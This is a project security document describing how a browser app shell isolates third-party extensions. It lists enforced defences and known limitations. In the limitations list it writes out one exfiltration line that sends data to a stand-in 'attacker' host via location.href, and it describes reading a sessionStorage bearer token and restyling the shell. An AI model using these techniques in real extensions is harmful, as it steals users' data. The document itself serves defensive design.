# Extension isolation in the browser

Web parts of extensions run in the shell's own JavaScript realm, inside a Shadow DOM host. That is a deliberate trade for speed and a simple SDK; it is **not** a security boundary against code that is actively hostile. Trust comes from the install flow (signatures, approval of permissions, revocation), not from the browser sandbox. This page lists what the shell enforces, what it cannot, and the tests that pin both down (`tests/e2e/isolation.test.mjs`, which loads a deliberately hostile extension, `tests/e2e/fixtures/evil-ext`).

## What is enforced

| Attack | Defence | Where |
|---|---|---|
| Read or write another extension's DOM through `host.shadowRoot` | Roots are `closed`; only the shell holds them. `Element.prototype.attachShadow` is locked before any extension loads, so it cannot be wrapped to capture roots, and a host cannot get a second root. `host.innerText` does not expose shadow content. | `shell/app.ts`, `shell/boot.js` |
| CSS leak extension to shell, and shell to extension | Styles live in the extension's own root; global rules do not pierce it and its rules do not escape it. | e2e "CSS does not leak" |
| Prototype pollution, patching `Object`, `Array`, `Function`, `JSON`, `Promise`, ... | Built-ins and their prototypes are frozen in `boot.js` before the first extension runs. Assignments to a built-in throw `TypeError`. Ordinary per-object overrides such as `vnode.constructor = undefined` keep working (the "override mistake" repair, as in SES). | `shell/boot.js` |
| Replacing `window.fetch` to intercept the shell's API calls | `fetch` is locked non-writable. | `shell/boot.js` |
| Sending data to another origin (fetch, image, beacon, WebSocket, EventSource, script, `import()`, stylesheet, iframe, form post, worker) | `Content-Security-Policy` on the shell page: `default-src 'self'`, `connect-src 'self'`, `img-src 'self' data:`, `frame-src 'none'`, `form-action 'self'`, `object-src 'none'`, `base-uri 'none'`. | `core/server/httpapi/shell.go` |
| Open an absolute or traversing URL through the SDK | `ctx.api.fetch` accepts only `/v1/...` and the extension's own `/x/<id>/...`. | `packages/sdk/src/host.ts` |
| Embedding the shell in another site (clickjacking), reaching it through `window.opener` | `X-Frame-Options: DENY`, `frame-ancestors 'none'`, `Cross-Origin-Opener-Policy: same-origin`. | shell response headers |
| Reading another extension's private state through `ctx.points` | Extension points are the only channel. The owner receives only contributions that passed its JSON Schema and that its manifest declared; a contributor needs a declared `dependencies[].points` entry and the shell checks `provides` ownership. Handlers get frozen copies, never roots or contexts. The registry is lazy-loaded and refuses (`noPoints`) when no enabled extension declares points. The server re-validates every contribution. | `packages/sdk/src/points.ts`, `core/server/extdeps` |
| Reading boot data and the auth header factory from `window` | `window.__NEBULA__` is deleted once the shell has read it. | `shell/app.ts` |

## What the browser model cannot prevent

These are properties of running third party code in the same document. They are tested as "KNOWN LIMITATION" so a change in either direction is noticed.

1. **Reading the shell DOM.** Extension code can `document.querySelector` anything outside shadow roots (nav, other light-DOM content). Shadow DOM isolates CSS and accidents, not intent.
2. **Global styles.** An extension can append a `<style>` to `document.head` and restyle the shell (UI redress, hiding content).
3. **Origin storage.** `localStorage`, `sessionStorage`, IndexedDB and cookies readable by JavaScript are shared by every extension and the shell. In particular a bearer token the shell keeps in `sessionStorage` (the `#token=` login used for development and API tokens) is readable. Production deployments authenticate with the `HttpOnly` session cookie, which scripts cannot read. `ctx.storage` (per extension namespace) is not implemented yet and fails closed.
4. **Navigation based exfiltration.** CSP cannot stop `location.href = "https://attacker/?" + data`, `window.open`, or clicking a link. A malicious extension can send small amounts of data this way.
5. **Same-origin API calls with the user's session.** An extension can call any `/v1` endpoint the user may call (the `ctx.api` path check is a guard rail, not a boundary: `fetch("/v1/...")` works). Server side, scopes, tenant isolation, approvals and the audit log still apply; the extension's declared permissions gate the WASM host, not the REST API.
6. **CSP and inline script.** `script-src` needs `'unsafe-inline'` because the import map is built in the page from `/v1/boot`. Injected markup would therefore run; extensions must not be able to inject markup into the shell (they only get their own root). Moving the import map to a server rendered nonce is a future hardening.
7. **Fresh realms.** `about:blank` iframes (not blocked by `frame-src`) give access to unfrozen built-ins in a new realm. Those objects cannot be passed to shell code without the shell choosing to use them, and the iframe inherits the CSP, so it gains no network access.
8. **Denial of service.** A busy loop or large allocation freezes the tab. Nothing in the browser model prevents it.

## Consequences

- Install extensions you trust, signed and with their permissions reviewed. The store enforces this; the browser does not.
- Anything that must hold against hostile code belongs on the server (WASM host with capability checks, scopes, tenant isolation) or in a sandboxed `<iframe sandbox>` with a postMessage bridge. The latter is the planned isolation level `iframe` for extensions that need it; the manifest field `web.isolation` reserves it.
- Polyfills or libraries that assign to built-ins (`Array.prototype.x = ...`) fail under the frozen intrinsics. Ship them as ES modules with no global patching.
